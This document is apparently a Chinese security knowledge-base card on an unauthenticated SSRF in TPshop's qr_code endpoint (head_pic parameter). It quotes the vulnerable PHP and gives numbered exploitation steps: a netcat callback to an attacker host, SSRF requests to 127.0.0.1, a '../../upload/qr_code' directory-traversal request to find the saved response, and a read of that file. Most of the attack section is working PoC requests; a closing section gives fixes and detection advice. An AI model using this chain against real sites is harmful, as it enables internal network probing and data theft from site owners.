---
id: web-generic-ssrf-tpshop-qr-code-head-pic-curl-response-file-echo
title: TPshop 前台 qr_code 的 head_pic 参数 curl SSRF：仅要求 http 前缀（http/s），响应写入 upload/qr_code/<time><rand>.png 留存（Image::open 报错不删文件），配合 fileList 目录遍历枚举定位即得盲 SSRF 回显
type: scenario
domain: web
path: web/generic/ssrf
technique: tpshop-qr-code-head-pic-curl-ssrf-response-file-landing
tags:
- php
- tpshop
- thinkphp
- ssrf
- curl
- file-write
- blind-ssrf
- directory-traversal
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1323
  verified_at: '2026-12-16T14:48:51+08:00'
  notes: 已对照原文与 12 张图核对：04/05 图 qr_code 源码（strpos($head_pic,'http')===0 → curl_exec → file_put_contents($head_pic_path) 再 Image::open），06 图 nc -l 2020 收到 GET / HTTP/1.1 回连，08 图 System Error『Illegal image file』Image.php line 65 / Call Stack Index.php line 158，07/09 图 fileList?path=../../upload/qr_code 前后文件数 3→5 出现新随机名 png，10 图 view-source:/public/upload/qr_code/15573123719552.png 读出 SSRF 抓回 HTML；11 图说明 http 前缀限制无法用其他协议。全链成立，与 image-extract(后台/协议不限/file://)、otcms 等卡不同；dedup 仅自匹配。
url: /docs/web/generic/ssrf/web-generic-ssrf-tpshop-qr-code-head-pic-curl-response-file-echo/
draft: false
kb_aliases:
- TPshop SSRF
- qr_code head_pic SSRF
- head_pic curl 任意 URL
- TPshop 二维码接口 SSRF
- 响应落盘 SSRF 回显
- SSRF 文件枚举回显
---

## 一句话结论

TPshop 前台 `/index.php/home/index/qr_code`（未授权）取 GET 参数 `head_pic`，只要 `strpos($head_pic,'http')===0` 就把它交给 `curl_init()/CURLOPT_URL/curl_exec()` 请求；拿到内容后 `file_put_contents($qr_code_path.time().rand(1,10000).'.png', $file_content)` 写入 `public/upload/qr_code/`。随后 `Image::open()` 对非图片内容抛出 `ImageException('Illegal image file')` 报错，但文件已落盘。文件名是「秒级时间戳+1~10000 随机数」，可用同站 `Uploadify::fileList?path=../../upload/qr_code` 目录遍历枚举请求前后新增的 png，再 `view-source:/public/upload/qr_code/<name>.png` 读出 SSRF 响应正文——把盲 SSRF 变成可回显读取。

## 原理

- **入口**：`/application/home/controller/index.php` 的 `qr_code()`（前台、无登录校验）：
  ```php
  $url = isset($_GET['data']) ? $_GET['data'] : '';
  $url = urldecode($url);
  $head_pic = input('get.head_pic', '');
  $back_img = input('get.back_img', '');
  $valid_date = input('get.valid_date', 0);
  $qr_code_path = UPLOAD_PATH.'qr_code/';
  ... // 先生成二维码 png、可选水印
  if ($head_pic) {
      // 如果是网络头像
      if (strpos($head_pic, 'http') === 0) {
          $ch = curl_init();
          curl_setopt($ch, CURLOPT_URL, $head_pic);
          curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
          $file_content = curl_exec($ch);
          curl_close($ch);
          if ($file_content) {
              $head_pic_path = $qr_code_path.time().rand(1, 10000).'.png';
              file_put_contents($head_pic_path, $file_content);
              $head_pic = $head_pic_path;
          }
      }
  }
  ```
- **SSRF 成因**：`head_pic` 仅受 `strpos($head_pic,'http') === 0` 约束（前缀 http，`http://` 与 `https://` 均可），无域名/IP 白名单、无内网地址过滤、curl 默认不跟随 302；可打任意 HTTP(S) 资源（内网服务、本机 Web、攻击者回连地址）。`file://`、`dict://`、`gopher://` 等其它协议因前缀不是 `http` 被拒（原文「无法使用其他协议进一步利用」）。
- **响应落盘**：响应体不为空时写入 `UPLOAD_PATH.'qr_code/'` 下命名 `<time()><rand(1,10000)>.png` 的 PNG 扩展名文件——即使内容不是图片也不校验，`file_put_contents` 后把 `$head_pic` 指向该本地路径。
- **报错不删文件**：之后本地头像是走 `Image::open($head_pic)`（topthink ThinkPHP Image）；它用 `getimagesize` 检查，非图片内容会 `throw new ImageException('Illegal image file')`（Image.php line 65），页面显示 System Error。异常发生在写盘之后，落盘文件留在 `upload/qr_code/`。
- **盲 SSRF → 回显**：文件名不可预测（`time()` 秒级 + `rand(1,10000)`），但同站有前台 `Uploadify::fileList` 目录遍历（`path=../../upload/qr_code` 返回该目录全部文件名/url/mtime），请求前后对比即可找到新 png，再直接访问 `/public/upload/qr_code/<name>.png` 读取 SSRF 响应正文（原文用 `view-source:` 读出目标首页 HTML 源码）。
- **回连验证**：攻击机 `nc -vv -l -p 2020`，把 `head_pic` 指向监听地址，收到目标发出的 `GET / HTTP/1.1`，证明 SSRF 与出网。

## 触发条件

- TPshop 部署且前台 `home/index/qr_code` 可访问（`/index.php/home/index/qr_code`）。
- 目标 PHP 启用 curl 扩展；`UPLOAD_PATH.'qr_code/'` 目录存在且 Web 进程可写。
- URL 需 `http` 开头（http:// 或 https://），其它协议不可用。
- 回显读取需能枚举 `upload/qr_code` 目录（同站点 `Uploadify/fileList` 目录遍历，或其它文件列举/爆破）。

## 利用步骤

1. 回连验证：攻击机起 `nc -vv -l -p 2020`；请求
   `http://target/index.php/home/index/qr_code?data=http://www.baidu.com&head_pic=http://<attacker>:2020`
   → 监听端收到 `GET / HTTP/1.1`。
2. SSRF 读取：把 `head_pic` 换成目标地址（如 `http://127.0.0.1` 或内网 HTTP 服务）触发请求；页面报 `Illegal image file`（System Error），忽略。
3. 列目录找落盘文件：请求
   `http://target/index.php/home/Uploadify/fileList?type=a&path=../../upload/qr_code`
   → 比对请求前后新增的 `<时间戳><随机数>.png` 文件名（如 `15573123719552.png`）。
4. 读取响应：`view-source:http://target/public/upload/qr_code/15573123719552.png`（或直接下载）得到 SSRF 抓回的响应正文（HTML/JSON 等）。
5. 反复调用可探测/读取内网 HTTP 服务。

## PoC

```text
# 1) 监听端看到回连
nc -vv -l -p 2020
Connection from 127.0.0.1 port ...
GET / HTTP/1.1
Host: 10.x.x.x:2020
Accept: */*

# 2) 让服务端抓取本机首页（内容非图片，写入后 Image::open 抛 Illegal image file）
GET /index.php/home/index/qr_code?data=http://www.baidu.com&head_pic=http://127.0.0.1 HTTP/1.1
Host: 127.0.0.1

# 3) 目录遍历枚举 upload/qr_code 新增文件
GET /index.php/home/Uploadify/fileList?type=a&path=../../upload/qr_code HTTP/1.1
Host: 127.0.0.1
# -> {"list":[{"url":"\/public\/upload\/user\/v\/..\/..\/upload\/qr_code\/15573123719552.png","name":"15573123719552.png",...}],"total":5}

# 4) 读取 SSRF 响应正文
view-source:http://127.0.0.1/public/upload/qr_code/15573123719552.png
```

## 变体与关联

- 变体：除 `head_pic` 外，`back_img` 会进入 `Image::open($back_img)`（本地路径打开，可作另一文件读取面）、`valid_date` 作为二维码水印文字，均非本 SSRF。
- 变体：没有目录遍历时可按 `time()+rand(1..10000)` 窗口爆破文件名（同一秒最多 1 万）；或有其它列举 `/public/upload/qr_code` 的办法。
- 关联：[[web-php-file-inclusion-tpshop-uploadify-filelist-path-traversal]]（同文章用 fileList 枚举落盘文件）、[[web-generic-ssrf-image-extract-curl-file-scheme-file-write-persist]]（curl SSRF 落盘 uploads）、[[web-generic-ssrf-cfitsio-efs-http-outfile-response]]、[[web-generic-ssrf-resumable-range-download-302-follow-stored-file-echo]]。
- 边界：只能 http(s)；curl 未设 CURLOPT_FOLLOWLOCATION，不跟 302；目录不可写/不存在则落盘失败；回显依赖找到文件名；`strpos($head_pic,'http')===0` 需 URL 字面上以 http 开头。

## 检测与防御

- 修复：`head_pic` 只允许本站白名单资源或上传后的相对路径，禁止用户输入直交 `curl`；对 SSRF 做内网/环回地址与协议白名单，并设置 `CURLOPT_FOLLOWLOCATION=0`、连接超时。
- 加固：`upload/qr_code` 禁止目录列举；上传的 .png 校验真实类型（`getimagesize`）；生产关闭详细报错页。
- 检测：对 `qr_code` 的请求中 `head_pic` 指向非本站/内网/公网回连域名；`upload/qr_code` 出现非图片内容的 png；`Uploadify/fileList` 带 `../` 的目录枚举；DNS/网络日志显示 Web 进程异常出站。
